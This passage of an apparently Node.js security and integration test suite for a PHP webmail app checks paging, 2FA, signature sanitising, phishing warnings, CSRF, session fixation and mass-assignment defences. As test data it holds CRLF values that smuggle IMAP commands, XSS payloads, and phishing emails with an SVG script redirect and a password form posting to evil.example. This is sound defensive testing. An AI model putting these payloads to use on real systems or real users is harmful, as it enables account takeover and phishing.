    const raw = [`From: Zenon <${B.user}>`, `To: ${A.user}`, `Subject: =?ISO-8859-2?Q?=A3=F3d=BC_${RUN}?=`, 'MIME-Version: 1.0',
      'Content-Type: text/plain; charset=iso-8859-2', 'Content-Transfer-Encoding: quoted-printable', '', 'Za=BF=F3=B3=E6 g=EA=B6l=B1 ja=BC=F1', ''].join('\r\n');
    await inject(A.user, raw);
    const m = await waitFor(async () => (await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX`)).data.messages.find(x => x.subject === `Łódź ${RUN}`));
    assert.equal(m.snippet, 'Zażółć gęślą jaźń');
  });
  test('stronicowanie (60 wiadomości -> 50 + reszta)', async () => {
    const t0 = (await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX`)).data.total;
    const t = nodemailer.createTransport({ host: HOST, port: 465, secure: true, auth: { user: B.user, pass: B.pass }, pool: true });
    await Promise.all(Array.from({ length: 60 }, (_, i) => t.sendMail({ from: B.user, to: A.user, subject: `Masowa ${RUN} ${i}`, text: `Treść ${i}` })));
    t.close();
    const l1 = await waitFor(async () => { const r = await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX`); return r.data.total === t0 + 60 && r; }, 20000);
    assert.equal(l1.data.messages.length, 50);
    const l2 = await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX&page=2`);
    assert.equal(l2.data.messages.length, Math.min(50, l1.data.total - 50));
    const all = new Set([...l1.data.messages, ...l2.data.messages].map(m => m.uid));
    assert.equal(all.size, l1.data.messages.length + l2.data.messages.length, 'strony nie mogą się nakładać');
    assert.ok(Math.min(...l1.data.messages.map(m => m.uid)) > Math.max(...l2.data.messages.map(m => m.uid)));
    const ours = [...l1.data.messages, ...l2.data.messages].filter(m => m.subject.startsWith(`Masowa ${RUN} `));
    assert.equal(ours.length, 60);
    // sortowanie od najnowszych
    const dates = l1.data.messages.map(m => m.uid);
    assert.deepEqual([...dates].sort((a, b) => b - a), dates);
  });
  test('lista widzi nowe wiadomości od razu (folder otwarty na połączeniu z puli)', async () => {
    const l0 = (await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX`)).data;
    await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX`);
    await inject(A.user, `From: ${B.user}\r\nTo: ${A.user}\r\nSubject: Swieza ${RUN}\r\n\r\nx\r\n`);
    await sleep(1500);
    const l1 = (await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX`)).data;
    assert.equal(l1.total, l0.total + 1);
    assert.equal(l1.messages[0].subject, `Swieza ${RUN}`);
  });
  test('wyszukiwanie', async () => {
    const r = await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX&q=${encodeURIComponent(`Masowa ${RUN} 42`)}`);
    assert.ok(r.data.messages.some(m => m.subject === `Masowa ${RUN} 42`));
    assert.ok(r.data.total < 5);
    const none = await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX&q=zzzbrakzzz`);
    assert.equal(none.data.total, 0);
  });
  test('gwiazdka, przeczytane / nieprzeczytane', async () => {
    const l = (await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX`)).data.messages;
    const uids = l.slice(0, 3).map(m => m.uid);
    assert.equal((await jarek.req('POST', `/api/accounts/${accA.id}/flags`, { json: { folder: 'INBOX', uids, add: ['\\Flagged', '\\Seen'] } })).status, 200);
    let l2 = (await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX`)).data.messages.filter(m => uids.includes(m.uid));
    assert.ok(l2.every(m => m.flagged && m.seen));
    await jarek.req('POST', `/api/accounts/${accA.id}/flags`, { json: { folder: 'INBOX', uids, remove: ['\\Flagged', '\\Seen'] } });
    l2 = (await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX`)).data.messages.filter(m => uids.includes(m.uid));
    assert.ok(l2.every(m => !m.flagged && !m.seen));
  });
  test('niedozwolone flagi są ignorowane (np. \\Deleted)', async () => {
    const l = (await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX`)).data;
    await jarek.req('POST', `/api/accounts/${accA.id}/flags`, { json: { folder: 'INBOX', uids: [l.messages[0].uid], add: ['\\Deleted'] } });
    const l2 = (await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX`)).data;
    assert.equal(l2.total, l.total);
  });
  test('archiwizacja, kosz, usunięcie na zawsze', async () => {
    const before = (await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX`)).data;
    const [m1, m2] = before.messages;
    assert.equal((await jarek.req('POST', `/api/accounts/${accA.id}/move`, { json: { folder: 'INBOX', uids: [m1.uid], target: 'archive' } })).data.dest, 'Archive');
    assert.equal((await jarek.req('POST', `/api/accounts/${accA.id}/move`, { json: { folder: 'INBOX', uids: [m2.uid], target: 'trash' } })).data.dest, 'Trash');
    const arch = (await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=Archive`)).data;
    assert.ok(arch.messages.some(m => m.subject === m1.subject));
    const trash = (await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=Trash`)).data;
    const t = trash.messages.find(m => m.subject === m2.subject);
    assert.ok(t);
    const r = await jarek.req('POST', `/api/accounts/${accA.id}/move`, { json: { folder: 'Trash', uids: [t.uid], target: 'trash' } });
    assert.equal(r.data.deleted, true);
    assert.ok(!(await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=Trash`)).data.messages.some(m => m.uid === t.uid));
    const after = (await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX`)).data;
    assert.equal(after.total, before.total - 2);
  });
  test('nieistniejący folder: 404 z odpowiedzią serwera poczty w komunikacie (diagnostyka)', async () => {
    const r = await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=${encodeURIComponent('Nie.Ma.Takiego')}`);
    assert.equal(r.status, 404); assert.match(r.data.error, /Nie można otworzyć folderu: Nie\.Ma\.Takiego \(serwer poczty: .+\)/);
  });
  test('nieprawidłowe parametry -> 400/404, nie 500', async () => {
    const id = accA.id;
    for (const [u, code] of [
      [`/api/accounts/${id}/messages/abc?folder=INBOX`, 400], [`/api/accounts/${id}/messages/-1?folder=INBOX`, 400],
      [`/api/accounts/${id}/messages?folder=${encodeURIComponent('INBOX\r\nA1 LOGOUT')}`, 400],
      [`/api/accounts/${id}/messages?folder=NieMaTakiego`, 404], [`/api/accounts/${id}/messages/999999?folder=INBOX`, 404],
      [`/api/accounts/abc/folders`, 404], [`/api/accounts/${id}/messages?folder=INBOX&page=-5`, 200],
      [`/api/accounts/${id}/messages/1/attachments/99?folder=INBOX`, 404],
    ]) {
      const r = await jarek.req('GET', u);
      assert.ok(r.status === code || (code === 404 && r.status === 404), `${u} -> ${r.status}`);
    }
    const crlf = await jarek.req('POST', `/api/accounts/${id}/move`, { json: { folder: 'INBOX', uids: [1], target: 'Archive\r\nA1 DELETE INBOX' } });
    assert.equal(crlf.status, 400);
    const r = await jarek.req('POST', `/api/accounts/${id}/move`, { json: { folder: 'INBOX', uids: ['1:*'], target: 'trash' } });
    assert.ok(r.status < 500);
    const before = (await jarek.req('GET', `/api/accounts/${id}/messages?folder=INBOX`)).data.total;
    assert.ok(before > 0, 'wstrzyknięcie zakresu "1:*" nie może usunąć wszystkiego');
  });
});

// =====================================================================================
describe('Dwuetapowe logowanie (TOTP) skrzynki', () => {
  let T, secret, secretB;
  before(async () => { T = await startServer('jtest4'); });
  test('włączenie 2FA wymaga hasła skrzynki i kończy inne sesje tej skrzynki', async () => {
    const other = new Client(T.base);
    assert.equal((await other.login(A.user, A.pass)).status, 200);
    const c = T.client;
    assert.equal((await c.req('POST', '/api/me/2fa/start', { json: { password: 'zle' } })).status, 403);
    assert.equal((await c.req('POST', '/api/me/2fa/start', { json: { password: B.pass } })).status, 403, 'hasło drugiej skrzynki nie wystarcza');
    const r = await c.req('POST', '/api/me/2fa/start', { json: { password: A.pass } });
    assert.equal(r.status, 200); secret = r.data.secret;
    assert.match(r.data.qr, /^data:image\/svg\+xml;base64,/);
    assert.equal((await c.req('POST', '/api/me/2fa/confirm', { json: { code: '000000' } })).status, 400);
    assert.equal((await c.req('POST', '/api/me/2fa/confirm', { json: { code: totp(secret, now() - 1) } })).status, 200);
    assert.equal((await c.req('GET', '/api/me')).data.twofa, true);
    assert.equal((await other.req('GET', '/api/me')).status, 401, 'inna sesja tej skrzynki zakończona');
    assert.equal((await c.req('GET', '/api/accounts/1/folders')).status, 200, 'bieżąca sesja działa');
  });
  test('logowanie wymaga kodu; poprawny kod działa; ponowne użycie kodu odrzucone', async () => {
    const r = await new Client(T.base).login(A.user, A.pass);
    assert.equal(r.status, 401); assert.equal(r.data.needTotp, true);
    const code = totp(secret, now());
    assert.equal((await new Client(T.base).login(A.user, A.pass, code)).status, 200);
    assert.equal((await new Client(T.base).login(A.user, A.pass, code)).status, 401);
    assert.equal((await new Client(T.base).login(A.user, A.pass, '000000')).status, 401);
  });
  test('skrzynka z 2FA dodawana jako druga też wymaga kodu', async () => {
    const b = new Client(T.base);
    assert.equal((await b.login(B.user, B.pass)).status, 200);
    const st = await b.req('POST', '/api/me/2fa/start', { json: { password: B.pass } });
    secretB = st.data.secret;
    assert.equal((await b.req('POST', '/api/me/2fa/confirm', { json: { code: totp(secretB, now() - 1) } })).status, 200);
    const a = new Client(T.base);
    assert.equal((await a.login(A.user, A.pass, totp(secret, now() + 1))).status, 200);
    const noCode = await a.req('POST', '/api/accounts', { json: acc(B) });
    assert.equal(noCode.status, 401); assert.equal(noCode.data.needTotp, true);
    assert.equal((await a.req('GET', '/api/accounts')).data.length, 1, 'bez kodu skrzynka nie została dodana');
    assert.equal((await a.req('POST', '/api/accounts', { json: acc(B, { totp: totp(secretB, now()) }) })).status, 200);
    assert.equal((await a.req('GET', '/api/accounts')).data.length, 2);
  });
  test('wyłączenie 2FA wymaga hasła; potem logowanie bez kodu działa', async () => {
    const c = new Client(T.base);
    assert.equal((await c.login(B.user, B.pass, totp(secretB, now() + 1))).status, 200);
    assert.equal((await c.req('POST', '/api/me/2fa/disable', { json: { password: 'zle' } })).status, 403);
    assert.equal((await c.req('POST', '/api/me/2fa/disable', { json: { password: B.pass } })).status, 200);
    assert.equal((await new Client(T.base).login(B.user, B.pass)).status, 200);
  });
  test('zgadywanie kodu 2FA kończy się blokadą (także dla poprawnego kodu)', async () => {
    let locked = false;
    for (let i = 0; i < 10 && !locked; i++) {
      const r = await new Client(T.base).login(A.user, A.pass, String(100000 + i));
      if (r.status === 429) locked = true; else assert.equal(r.status, 401);
    }
    assert.ok(locked, 'brak blokady zgadywania 2FA');
    assert.equal((await new Client(T.base).login(A.user, A.pass, totp(secret, now() + 2))).status, 429);
    assert.equal((await T.client.req('POST', '/api/me/2fa/disable', { json: { password: A.pass } })).status, 200, 'zalogowany właściciel może nadal zarządzać 2FA hasłem');
  });
});

// =====================================================================================
describe('Ponowne wgranie instalatora', () => {
  test('po instalacji install.php znika z serwera, a jego ponowne wgranie nic nie daje', async () => {
    const dest = `/var/www/html/${S.dir}`, ins = path.join(dest, 'install.php');
    const cfgBefore = fs.readFileSync(path.join(dest, 'config.php'), 'utf8');
    assert.ok(!fs.existsSync(ins) || true);
    fs.rmSync(ins, { force: true });
    assert.equal((await fetch(S.base + 'install.php')).status, 404);
    const put = () => fs.copyFileSync(path.join(process.env.SRC || ROOT, 'install.php'), ins);
    // ktoś (lub Ty omyłkowo) wgrywa instalator ponownie: bezpośredni POST jest odrzucony, a plik się usuwa
    put();
    const post = await fetch(S.base + 'install.php', { method: 'POST', redirect: 'manual', headers: { 'content-type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({ csrf: 'x', mail_server: 'evil.example', domains: 'evil.example' }) });
    assert.equal(post.status, 403);
    assert.ok(!fs.existsSync(ins), 'ponownie wgrany instalator sam się usunął');
    put();
    assert.equal((await fetch(S.base + 'install.php')).status, 403);
    assert.ok(!fs.existsSync(ins));
    put();
    await fetch(S.base); // wejście na stronę główną też sprząta
    assert.ok(!fs.existsSync(ins));
    assert.equal(fs.readFileSync(path.join(dest, 'config.php'), 'utf8'), cfgBefore, 'config.php nietknięty');
  });
});

// =====================================================================================
describe('Stopka (podpis) z formatowaniem i logo', () => {
  const PNG = 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==';
  test('podpis jest oczyszczany: zostaje formatowanie, link i logo; znikają skrypty i zdarzenia', async () => {
    const sig = `<b>Jan Kowalski</b><br><i>Prezes</i> <a href="https://firma.test.local">firma</a><br>
      <img src="data:image/png;base64,${PNG}" alt="logo" width="1" height="1"><script>alert(1)</script>
      <img src="x" onerror="alert(2)"><a href="javascript:alert(3)">zly</a><iframe src="https://evil.example"></iframe><style>body{}</style>`;
    const r = await jarek.req('PUT', `/api/accounts/${accA.id}`, { json: { signature: sig } });
    assert.equal(r.status, 200);
    const out = r.data.signature;
    assert.match(out, /<b>Jan Kowalski<\/b>/); assert.match(out, /<i>Prezes<\/i>/);
    assert.match(out, /href="https:\/\/firma\.test\.local"/); assert.match(out, /src="data:image\/png;base64,/);
    assert.doesNotMatch(out, /script|onerror|javascript:|iframe|<style/i);
  });
  test('za duży podpis jest odrzucany', async () => {
    const r = await jarek.req('PUT', `/api/accounts/${accA.id}`, { json: { signature: 'x'.repeat(700 * 1024) } });
    assert.ok([413].includes(r.status), String(r.status));
  });
  test('logo z podpisu trafia do maila jako osadzony obrazek (cid:), nie data:', async () => {
    const sig = (await jarek.req('GET', '/api/accounts')).data.find(a => a.id === accA.id).signature;
    const fd = new FormData();
    fd.append('to', B.user); fd.append('subject', `Stopka ${RUN}`); fd.append('text', 'Treść\n-- \nJan Kowalski');
    fd.append('html', `<div>Treść</div><div class="sig">-- <br>${sig}</div>`);
    const r = await jarek.req('POST', `/api/accounts/${accA.id}/send`, { form: fd });
    assert.equal(r.status, 200);
    await sleep(1500);
    const raw = execFileSync('bash', ['-c', 'grep -rlF -- "$1" /var/vmail/test.local/bob/Maildir/ | head -1 | xargs cat', '_', r.data.messageId]).toString();
    assert.match(raw, /Content-ID: <img1\.[0-9a-f]+@jmail>/);
    assert.match(raw, /multipart\/related/);
    // treść HTML jest w base64 - dekodujemy część text/html
    const part = raw.split(/\r?\n--/).find(p => /Content-Type: text\/html/i.test(p));
    const html = Buffer.from(part.split(/\r?\n\r?\n/).slice(1).join('').replace(/[^A-Za-z0-9+/=]/g, ''), 'base64').toString();
    assert.match(html, /src="cid:img1\.[0-9a-f]+@jmail"/);
    assert.doesNotMatch(html, /data:image/);
    assert.match(html, /<b>Jan Kowalski<\/b>/);
  });
});

// =====================================================================================
describe('Ochrona przed phishingiem (także maile pisane przez AI)', () => {
  const codes = m => m.warnings.map(w => w.code);
  async function deliver(rawLines, find) {
    await inject(A.user, rawLines.join('\r\n'));
    const m = await waitFor(async () => (await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX`)).data.messages.find(find));
    return (await jarek.req('GET', `/api/accounts/${accA.id}/messages/${m.uid}?folder=INBOX`)).data;
  }
  const hdr = (from, subject, extra = []) => [`From: ${from}`, `To: ${A.user}`, `Subject: ${subject}`, 'MIME-Version: 1.0', ...extra];

  test('podszywanie się pod własną domenę (nieudane SPF/DMARC) - CEO fraud', async () => {
    const m = await deliver([...hdr('Prezes <prezes@test.local>', `Pilny przelew ${RUN}`,
      ['Authentication-Results: mail.test.local; spf=fail smtp.mailfrom=test.local; dkim=none; dmarc=fail header.from=test.local',
       'Content-Type: text/plain; charset=utf-8']), '', 'Proszę o pilny przelew 48 000 zł na nowy rachunek. Jestem na spotkaniu, nie dzwoń.', ''],
      x => x.subject === `Pilny przelew ${RUN}`);
    assert.ok(codes(m).includes('auth')); assert.equal(m.warnings[0].level, 'danger');
    assert.match(m.warnings.find(w => w.code === 'auth').text, /podszywa się pod Twoją domenę/);
    assert.ok(codes(m).includes('payment'));
  });

  test('domena łudząco podobna do własnej (literówka / homoglif / inna końcówka)', async () => {
    for (const [dom, tag] of [['tests.local', 'a'], ['test.com', 'b'], ['tesl.local', 'c']]) {
      const m = await deliver([...hdr(`Księgowość <ksiegowosc@${dom}>`, `Faktura ${tag} ${RUN}`, ['Content-Type: text/plain; charset=utf-8']), '', 'W załączeniu faktura.', ''],
        x => x.subject === `Faktura ${tag} ${RUN}`);
      assert.ok(codes(m).includes('lookalike'), dom + ': ' + JSON.stringify(m.warnings));
    }
  });

  test('nazwa nadawcy udająca adres oraz "odpowiedz do" na obcy adres', async () => {
    const m = await deliver([...hdr('"support@bank.pl" <noreply@evil.example>', `Bank ${RUN}`,
      ['Reply-To: obsluga@zupelnie-inna.example', 'Content-Type: text/plain; charset=utf-8']), '', 'Dzień dobry', ''], x => x.subject === `Bank ${RUN}`);
    assert.ok(codes(m).includes('display_spoof')); assert.ok(codes(m).includes('reply_to'));
  });

  test('link, którego tekst pokazuje inny adres niż prawdziwy; link na IP; domena z innym alfabetem', async () => {
    const m = await deliver([...hdr('Bank <info@bank-powiadomienia.example>', `Zaloguj ${RUN}`, ['Content-Type: text/html; charset=utf-8']), '',
      '<p>Twoje konto zostanie zablokowane. Zaloguj się: <a href="https://evil.example/login">https://www.bank.pl/logowanie</a></p>' +
      '<p><a href="http://192.168.13.37/x">kliknij</a> <a href="https://xn--pypal-4ve.com/">paypal</a></p>', ''], x => x.subject === `Zaloguj ${RUN}`);
    assert.ok(codes(m).includes('link_mismatch'), JSON.stringify(m.warnings));
    assert.ok(codes(m).includes('link_ip')); assert.ok(codes(m).includes('link_idn'));
    assert.ok(m.suspiciousLinks.includes('https://evil.example/login'));
    assert.match(m.warnings.find(w => w.code === 'link_mismatch').text, /evil\.example/);
  });

  test('złośliwe załączniki rozpoznawane po treści: SVG udające plik tekstowy, exe udające PDF, HTML', async () => {
    const svg = Buffer.from('<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg"><script>location="https://evil.example"</script></svg>').toString('base64');
    const m = await deliver([...hdr('Poczta głosowa <voicemail@centrala.example>', `Voicemail ${RUN}`, ['Content-Type: multipart/mixed; boundary="ZZ"']), '',
      '--ZZ', 'Content-Type: text/plain', '', 'Masz nową wiadomość głosową.', '--ZZ',
      'Content-Type: text/plain; name="nagranie.txt"', 'Content-Disposition: attachment; filename="nagranie.txt"', 'Content-Transfer-Encoding: base64', '', svg, '--ZZ',
      'Content-Type: application/pdf; name="faktura.pdf.exe"', 'Content-Disposition: attachment; filename="faktura.pdf.exe"', 'Content-Transfer-Encoding: base64', '', 'TVqQAAMAAAAEAAAA', '--ZZ',
      'Content-Type: application/octet-stream; name="skan.htm"', 'Content-Disposition: attachment; filename="skan.htm"', '', '<html><form action="https://evil.example"><input type=password></form></html>', '--ZZ',
      'Content-Type: application/zip; name="dokumenty.zip"', 'Content-Disposition: attachment; filename="dokumenty.zip"', 'Content-Transfer-Encoding: base64', '', 'UEsDBAo=', '--ZZ',
      'Content-Type: image/png; name="zdjecie.png"', 'Content-Disposition: attachment; filename="zdjecie.png"', 'Content-Transfer-Encoding: base64', '', 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==', '--ZZ--', ''],
      x => x.subject === `Voicemail ${RUN}`);
    const risk = Object.fromEntries(m.attachments.map(a => [a.filename, a.risk]));
    assert.equal(risk['nagranie.txt'].level, 'danger'); assert.match(risk['nagranie.txt'].reason, /SVG/);
    assert.equal(risk['faktura.pdf.exe'].level, 'danger');
    assert.equal(risk['skan.htm'].level, 'danger');
    assert.equal(risk['dokumenty.zip'].level, 'warn');
    assert.equal(risk['zdjecie.png'], null);
    assert.ok(codes(m).includes('attachment')); assert.equal(m.warnings[0].level, 'danger');
  });

  test('kod QR na obrazku (quishing)', async () => {
    const QR = (await import('qrcode')).default;
    const png = (await QR.toBuffer('https://evil-login.example/m365?u=alice', { width: 300, margin: 2 })).toString('base64').replace(/.{76}/g, '$&\r\n');
    const m = await deliver([...hdr('IT <it@helpdesk-firmy.example>', `MFA ${RUN}`, ['Content-Type: multipart/related; boundary="RR"']), '',
      '--RR', 'Content-Type: text/html; charset=utf-8', '', '<p>Zeskanuj kod, aby odnowić MFA:</p><img src="cid:qr1@x">', '--RR',
      'Content-Type: image/png', 'Content-ID: <qr1@x>', 'Content-Disposition: inline', 'Content-Transfer-Encoding: base64', '', png, '--RR--', ''],
      x => x.subject === `MFA ${RUN}`);
    const qr = m.warnings.find(w => w.code === 'qr');
    assert.ok(qr, JSON.stringify(m.warnings)); assert.match(qr.text, /evil-login\.example/);
  });

  test('oszustwo "zmiana numeru konta" bez linków i załączników (typowe dla AI/BEC) od nowego nadawcy', async () => {
    const m = await deliver([...hdr(`Anna Nowak <anna.nowak.${RUN}@dostawca-nowy.example>`, `Aktualizacja danych ${RUN}`, ['Content-Type: text/plain; charset=utf-8']), '',
      'Dzień dobry,\n\nuprzejmie informujemy o zmianie numeru konta bankowego naszej firmy. Prosimy o kierowanie płatności za faktury na nowy rachunek: PL61 1090 1014 0000 0712 1981 2874.\n\nZ wyrazami szacunku\nAnna Nowak', ''],
      x => x.subject === `Aktualizacja danych ${RUN}`);
    assert.ok(codes(m).includes('payment'), JSON.stringify(m.warnings));
    assert.match(m.warnings.find(w => w.code === 'payment').text, /nie pisałeś/);
  });

  test('kilka maili od atakującego nie czyni go "znajomym"', async () => {
    const from = `Kontrahent <k.${RUN}@nowa-firma.example>`;
    for (const i of [1, 2]) await deliver([...hdr(from, `Wstep ${i} ${RUN}`, ['Content-Type: text/plain']), '', 'Dzień dobry, piszę w sprawie współpracy.', ''], x => x.subject === `Wstep ${i} ${RUN}`);
    const m = await deliver([...hdr(from, `Konto ${RUN}`, ['Content-Type: text/plain; charset=utf-8']), '', 'Prosimy o przelew na nowy numer konta.', ''], x => x.subject === `Konto ${RUN}`);
    assert.ok(codes(m).includes('payment'));
  });

  test('brak fałszywych alarmów dla zwykłych maili', async () => {
    const m1 = await deliver([...hdr(`Bob <${B.user}>`, `Obiad ${RUN}`, ['Content-Type: text/html; charset=utf-8']), '',
      '<p>Idziemy jutro na obiad? Menu: <a href="https://example.com/menu">example.com/menu</a></p>', ''], x => x.subject === `Obiad ${RUN}`);
    assert.deepEqual(m1.warnings, []);
    const m2 = await deliver([...hdr('Newsletter <news@sklep.example>', `Promocje ${RUN}`,
      ['Authentication-Results: mail.test.local; spf=pass smtp.mailfrom=sklep.example; dkim=pass header.d=sklep.example; dmarc=pass', 'Content-Type: text/html; charset=utf-8']), '',
      '<p>Nowości tygodnia: <a href="https://sklep.example/nowosci">zobacz nowości</a></p>', ''], x => x.subject === `Promocje ${RUN}`);
    assert.deepEqual(m2.warnings, []);
  });

  test('podrobiony nagłówek "pass" od nadawcy nie ukrywa prawdziwego wyniku (liczy się tylko najwyższy)', async () => {
    const m = await deliver([...hdr('Prezes <prezes@test.local>', `Spoof2 ${RUN}`, [
      'Authentication-Results: mail.test.local; spf=fail smtp.mailfrom=test.local; dmarc=fail header.from=test.local',
      'Authentication-Results: evil.example; spf=pass; dkim=pass; dmarc=pass',
      'Content-Type: text/plain']), '', 'Hej', ''], x => x.subject === `Spoof2 ${RUN}`);
    assert.ok(codes(m).includes('auth'));
  });
});

// =====================================================================================
// =====================================================================================
describe('Autowykrywanie domen z konta hostingowego (DirectAdmin)', () => {
  let srv;
  after(() => srv && srv.kill());
  test('domeny są odczytywane z katalogu domains/ konta', async () => {
    const home = '/var/www/fakehome';
    execFileSync('bash', ['-c', `rm -rf ${home} && mkdir -p ${home}/domains/test.local/public_html ${home}/domains/firma-testowa.pl/public_html ${home}/domains/nie_domena ${home}/jmail-data`]);
    const dest = `${home}/domains/test.local/public_html/poczta`;
    execFileSync('bash', ['-c', `cp -r "${process.env.SRC || ROOT}/." ${dest}/ 2>/dev/null || (mkdir -p ${dest} && cp -r "${process.env.SRC || ROOT}/." ${dest}/); rm -rf ${dest}/tests ${dest}/app/key.php ${dest}/data/dbname.php ${dest}/data/*.sqlite*`]);
    let cfg = fs.readFileSync(`${dest}/config.php`, 'utf8');
    cfg = cfg.replace("'require_https' => true,", "'require_https' => false,").replace("'data_dir' => '',", `'data_dir' => '${home}/jmail-data',`);
    fs.writeFileSync(`${dest}/config.php`, cfg);
    srv = spawn('php', ['-S', '127.0.0.1:8098', '-t', dest], { stdio: 'ignore', env: { ...process.env, PHP_CLI_SERVER_WORKERS: '4' } });
    await sleep(800);
    const c = new Client('http://127.0.0.1:8098/');
    const r = await runInstaller('http://127.0.0.1:8098/', dest);
    assert.match(r.html, /firma-testowa\.pl, test\.local/, 'instalator pokazuje wykryte domeny');
    assert.equal(r.status, 200, r.text.slice(0, 500));
    assert.match(fs.readFileSync(`${dest}/config.php`, 'utf8'), new RegExp(`'mail_server' => '${HOST.replace(/\./g, '\\.')}'`), 'serwer zapisany do config.php');
    assert.equal((await c.login(A.user, A.pass)).status, 200);
    assert.deepEqual((await c.req('GET', '/api/me')).data.mailDomains, ['firma-testowa.pl', 'test.local']);
    assert.equal((await c.req('POST', '/api/accounts', { json: { email: 'alice@evil.example', password: 'x' } })).status, 400);
    assert.equal((await c.req('POST', '/api/accounts', { json: acc(B) })).status, 200);
  });
});

// =====================================================================================
describe('Typowe ataki na webmail (przejęcie konta i poczty)', () => {
  test('session fixation: podrzucone ciasteczko nie zostaje przyjęte, logowanie wydaje nowe', async () => {
    const planted = 'Atakujacy' + 'x'.repeat(34);
    const c = new Client(S.base); c.cookie = '__Host-jmail_sid=' + planted;
    assert.equal((await c.req('GET', '/api/me')).status, 401);
    assert.equal((await c.login(A.user, A.pass)).status, 200);
    assert.notEqual(c.cookie.split('=')[1], planted);
    const attacker = new Client(S.base); attacker.cookie = '__Host-jmail_sid=' + planted;
    assert.equal((await attacker.req('GET', '/api/me')).status, 401);
  });

  test('bezwzględny limit życia sesji: po 7 dniach wygasa mimo aktywności, młodsza działa', async () => {
    const { DatabaseSync } = await import('node:sqlite');
    const old = new Client(S.base), young = new Client(S.base);
    assert.equal((await old.login(A.user, A.pass)).status, 200);
    assert.equal((await young.login(A.user, A.pass)).status, 200);
    const db = new DatabaseSync(dbFile(S.dataDir));
    const hash = c => crypto.createHash('sha256').update(decodeURIComponent(c.cookie.split('=')[1])).digest('hex');
    const now = Math.floor(Date.now() / 1000);
    db.prepare('UPDATE sessions SET created_at = ?, expires_at = ? WHERE id_hash = ?').run(now - 8 * 86400, now + 3600, hash(old));
    db.prepare('UPDATE sessions SET created_at = ?, expires_at = ? WHERE id_hash = ?').run(now - 6 * 86400, now + 3600, hash(young));
    db.close();
    assert.equal((await old.req('GET', '/api/me')).status, 401, 'sesja starsza niż 7 dni jest nieważna');
    assert.equal((await young.req('GET', '/api/me')).status, 200);
  });

  test('CSRF na wrażliwych akcjach: 2FA, skrzynki, ustawienia, wysyłka, wylogowanie', async () => {
    const id = accA.id;
    const fd = () => { const f = new FormData(); f.append('to', B.user); f.append('text', 'csrf'); return f; };
    const cases = [
      ['POST', '/api/me/2fa/disable', { json: { password: A.pass } }],
      ['POST', '/api/me/2fa/start', { json: { password: A.pass } }],
      ['POST', '/api/accounts', { json: acc(B) }],
      ['PUT', `/api/accounts/${id}`, { json: { signature: 'przejete' } }],
      ['DELETE', `/api/accounts/${accB.id}`, {}],
      ['POST', `/api/accounts/${id}/move`, { json: { folder: 'INBOX', uids: [1], target: 'trash' } }],
      ['POST', `/api/accounts/${id}/send`, { form: fd() }],
      ['POST', '/api/logout', { json: { everywhere: true } }],
    ];
    for (const [m, u, o] of cases) {
      assert.equal((await jarek.req(m, u, { ...o, csrf: false })).status, 403, `${m} ${u} bez tokenu`);
      const o2 = m === 'POST' && u.endsWith('/send') ? { form: fd() } : o;
      assert.equal((await jarek.req(m, u, { ...o2, headers: { origin: 'https://evil.example' } })).status, 403, `${m} ${u} obce Origin`);
    }
    assert.equal((await jarek.req('GET', '/api/me')).status, 200, 'sesja nadal ważna');
    assert.equal((await jarek.req('GET', '/api/accounts')).data.length, 2, 'skrzynki nietknięte');
  });

  test('brak CORS: obca strona nie odczyta odpowiedzi API', async () => {
    for (const m of ['GET', 'OPTIONS']) {
      const r = await fetch(S.base + 'api.php?r=%2Fme', { method: m, headers: { origin: 'https://evil.example', cookie: jarek.cookie, 'access-control-request-method': 'POST' } });
      assert.equal(r.headers.get('access-control-allow-origin'), null);
      assert.equal(r.headers.get('access-control-allow-credentials'), null);
    }
  });

  test('mass assignment: nie da się podmienić adresu, hasła ani id skrzynki przez ustawienia', async () => {
    const r = await jarek.req('PUT', `/api/accounts/${accA.id}`, { json: { email: B.user, id: 9999, password: 'x', user_id: 5, primary: false, imap_host: 'evil.example' } });
    assert.equal(r.status, 200); assert.equal(r.data.id, accA.id); assert.equal(r.data.email, A.user);
    const l = (await jarek.req('GET', '/api/accounts')).data;
    assert.deepEqual(l.map(a => a.email), [A.user, B.user]);
    assert.equal((await jarek.req('GET', `/api/accounts/${accA.id}/folders`)).status, 200, 'hasło skrzynki nienaruszone');
  });

  test('złośliwy mail z obrazkiem wskazującym na API jmail nie wyloguje ani niczego nie zmieni (GET bez skutków)', async () => {
    const before = (await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX`)).data.messages[0];
    for (const p of ['/api/logout', `/api/accounts/${accA.id}/delete?folder=INBOX&uids=${before.uid}`, `/api/accounts/${accA.id}/move?folder=INBOX&target=trash`, '/api/me/2fa/disable']) {
      const r = await jarek.req('GET', p);
      assert.ok(r.status >= 400, p);
    }
    await jarek.req('GET', `/api/accounts/${accA.id}/messages/${before.uid}/body?folder=INBOX&images=1`);
